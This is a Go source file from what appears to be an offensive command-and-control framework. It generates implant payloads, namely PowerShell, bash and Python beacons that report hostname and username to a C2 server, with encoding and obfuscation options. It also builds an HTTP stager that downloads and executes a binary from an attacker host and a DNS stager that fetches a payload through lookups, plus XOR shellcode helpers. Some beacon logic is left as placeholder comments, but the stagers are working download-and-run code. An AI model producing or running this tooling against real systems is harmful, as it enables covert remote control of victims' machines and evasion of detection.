package c2

import (
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"strings"

	"alfannan/core"
)

type PayloadType string

const (
	PayloadShellcode PayloadType = "shellcode"
	PayloadPE        PayloadType = "pe"
	PayloadDLL       PayloadType = "dll"
	PayloadPowerShell PayloadType = "powershell"
	PayloadBash      PayloadType = "bash"
	PayloadPython    PayloadType = "python"
	PayloadBeacon    PayloadType = "beacon"
)

type PayloadConfig struct {
	Type       PayloadType `json:"type"`
	Arch       string      `json:"arch"`
	OS         string      `json:"os"`
	Format     string      `json:"format"`
	Encode     bool        `json:"encode"`
	EncKey     string      `json:"enc_key"`
	SleepTime  int         `json:"sleep_time"`
	JitterPct  int         `json:"jitter_pct"`
	C2URL      string      `json:"c2_url"`
	UserAgent  string      `json:"user_agent"`
	KillDate   string      `json:"kill_date"`
	Obfuscate  bool        `json:"obfuscate"`
}

type PayloadGenerator struct {
	Cfg     core.C2Config
	Crypto  *CryptoManager
	Profile *C2Profile
}

func NewPayloadGenerator(cfg core.C2Config) *PayloadGenerator {
	return &PayloadGenerator{
		Cfg:    cfg,
		Crypto: NewCryptoManager(cfg.PSK),
	}
}

func (pg *PayloadGenerator) Generate(config PayloadConfig) ([]byte, error) {
	switch config.Type {
	case PayloadBeacon:
		return pg.generateBeacon(config)
	case PayloadPowerShell:
		return pg.generatePowerShell(config)
	case PayloadBash:
		return pg.generateBash(config)
	case PayloadPython:
		return pg.generatePython(config)
	default:
		return nil, fmt.Errorf("unsupported payload type: %s", config.Type)
	}
}

func (pg *PayloadGenerator) generateBeacon(config PayloadConfig) ([]byte, error) {
	beaconConfig := map[string]interface{}{
		"c2_url":     config.C2URL,
		"sleep":      config.SleepTime,
		"jitter":     config.JitterPct,
		"user_agent": config.UserAgent,
		"kill_date":  config.KillDate,
		"psk":        pg.Cfg.PSK,
	}

	cfgJSON, _ := json.Marshal(beaconConfig)
	encoded := base64.StdEncoding.EncodeToString(cfgJSON)

	if config.Obfuscate {
		encoded = pg.obfuscateString(encoded)
	}

	template := `func Main() {
		config := %q
		// beacon logic
		for { /* heartbeat loop */ }
	}`

	payload := fmt.Sprintf(template, encoded)
	return []byte(payload), nil
}

func (pg *PayloadGenerator) generatePowerShell(config PayloadConfig) ([]byte, error) {
	c2URL := config.C2URL
	if c2URL == "" {
		c2URL = fmt.Sprintf("http://%s:%d", pg.Cfg.ListenAddr, pg.Cfg.ListenPort)
	}

	script := fmt.Sprintf(`$c2 = '%s'
$sleep = %d
while($true) {
	try {
		$agent = @{id=''; hostname=$env:COMPUTERNAME; username=$env:USERNAME; os='windows'} | ConvertTo-Json
		$resp = Invoke-RestMethod -Uri $c2 -Method POST -Body $agent -ContentType 'application/json'
		if ($resp.tasks) { $resp.tasks | ForEach-Object { /* execute task */ } }
	} catch {}
	Start-Sleep -Seconds ($sleep/1000)
}`, c2URL, config.SleepTime)

	if config.Encode {
		script = base64.StdEncoding.EncodeToString([]byte(script))
		script = fmt.Sprintf("powershell -Enc %s", script)
	}

	return []byte(script), nil
}

func (pg *PayloadGenerator) generateBash(config PayloadConfig) ([]byte, error) {
	c2URL := config.C2URL
	if c2URL == "" {
		c2URL = fmt.Sprintf("http://%s:%d", pg.Cfg.ListenAddr, pg.Cfg.ListenPort)
	}

	script := fmt.Sprintf(`#!/bin/bash
C2="%s"
SLEEP=%d
while true; do
	curl -s --data "{}" $C2 2>/dev/null
	sleep $((SLEEP/1000))
done`, c2URL, config.SleepTime)

	return []byte(script), nil
}

func (pg *PayloadGenerator) generatePython(config PayloadConfig) ([]byte, error) {
	c2URL := config.C2URL
	if c2URL == "" {
		c2URL = fmt.Sprintf("http://%s:%d", pg.Cfg.ListenAddr, pg.Cfg.ListenPort)
	}

	script := fmt.Sprintf(`#!/usr/bin/env python3
import requests, time, json
C2 = "%s"
SLEEP = %d
while True:
	try:
		r = requests.post(C2, json={"id": "", "hostname": __import__('socket').gethostname()})
		if r.ok:
			pass
	except: pass
	time.sleep(SLEEP/1000)
`, c2URL, config.SleepTime)

	return []byte(script), nil
}

func (pg *PayloadGenerator) obfuscateString(s string) string {
	var result strings.Builder
	for i, c := range s {
		if i%3 == 0 {
			result.WriteString(fmt.Sprintf("\\x%02x", c))
		} else {
			result.WriteRune(c)
		}
	}
	return result.String()
}

func (pg *PayloadGenerator) GenerateStager(lhost string, lport int, protocol string) []byte {
	switch protocol {
	case "http", "https":
		return pg.generateHTTPStager(lhost, lport)
	case "dns":
		return pg.generateDNSStager(lhost, lport)
	default:
		return pg.generateHTTPStager(lhost, lport)
	}
}

func (pg *PayloadGenerator) generateHTTPStager(lhost string, lport int) []byte {
	url := fmt.Sprintf("http://%s:%d/payload", lhost, lport)

	stager := fmt.Sprintf(`package main

import (
	"io"
	"net/http"
	"os"
	"syscall"
	"time"
)

func main() {
	resp, err := http.Get("%s")
	if err != nil {
		return
	}
	defer resp.Body.Close()

	data, err := io.ReadAll(resp.Body)
	if err != nil {
		return
	}

	f, _ := os.CreateTemp("", "*.bin")
	defer os.Remove(f.Name())
	f.Write(data)
	f.Close()

	syscall.Exec(f.Name(), []string{}, os.Environ())
}`, url)

	return []byte(stager)
}

func (pg *PayloadGenerator) generateDNSStager(lhost string, lport int) []byte {
	stager := fmt.Sprintf(`package main

import (
	"encoding/hex"
	"fmt"
	"net"
	"os"
	"strings"
)

func main() {
	domain := "%s"
	var data []byte
	for i := 0; i < 256; i++ {
		query := fmt.Sprintf("stager.%%d.%%s", i, domain)
		addrs, err := net.LookupHost(query)
		if err != nil {
			break
		}
		if len(addrs) > 0 {
			hexData := strings.Split(addrs[0], ".")[0]
			part, _ := hex.DecodeString(hexData)
			data = append(data, part...)
		}
	}
	os.WriteFile("payload.bin", data, 0755)
}`, lhost)

	return []byte(stager)
}

func EncodeShellcode(data []byte, key string) (string, error) {
	encoded := make([]byte, len(data))
	for i := range data {
		encoded[i] = data[i] ^ key[i%len(key)]
	}
	return hex.EncodeToString(encoded), nil
}

func DecodeShellcode(encoded string, key string) ([]byte, error) {
	data, err := hex.DecodeString(encoded)
	if err != nil {
		return nil, err
	}
	decoded := make([]byte, len(data))
	for i := range data {
		decoded[i] = data[i] ^ key[i%len(key)]
	}
	return decoded, nil
}


